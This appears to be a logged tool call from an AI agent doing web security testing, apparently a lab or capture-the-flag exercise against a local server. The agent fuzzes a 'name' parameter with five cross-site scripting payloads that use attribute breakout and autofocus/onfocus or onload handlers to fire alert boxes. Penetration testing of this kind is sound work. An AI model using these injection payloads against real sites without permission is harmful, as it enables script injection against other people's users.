# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试可自动触发的 alert 载荷","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-body-size":1400,"max-requests":10,"query":{"name":"{{params(p)}}"},"timeout":20,"url":"http://127.0.0.1:32915/page","variables":{"p":["\"\u003e\u003cinput autofocus onfocus=alert(\"XSS\")\u003e","\"\u003e\u003cimg src=x onload=alert(\"XSS\")\u003e","\"\u003e\u003cbody onload=alert(\"XSS\")\u003e","autofocus onfocus=alert(\"XSS\") a=\"","\"\u003e\u003cinput autofocus onfocus=alert(\"XSS\") x=\""]}},"identifier":"test_autofire_payloads"}
```

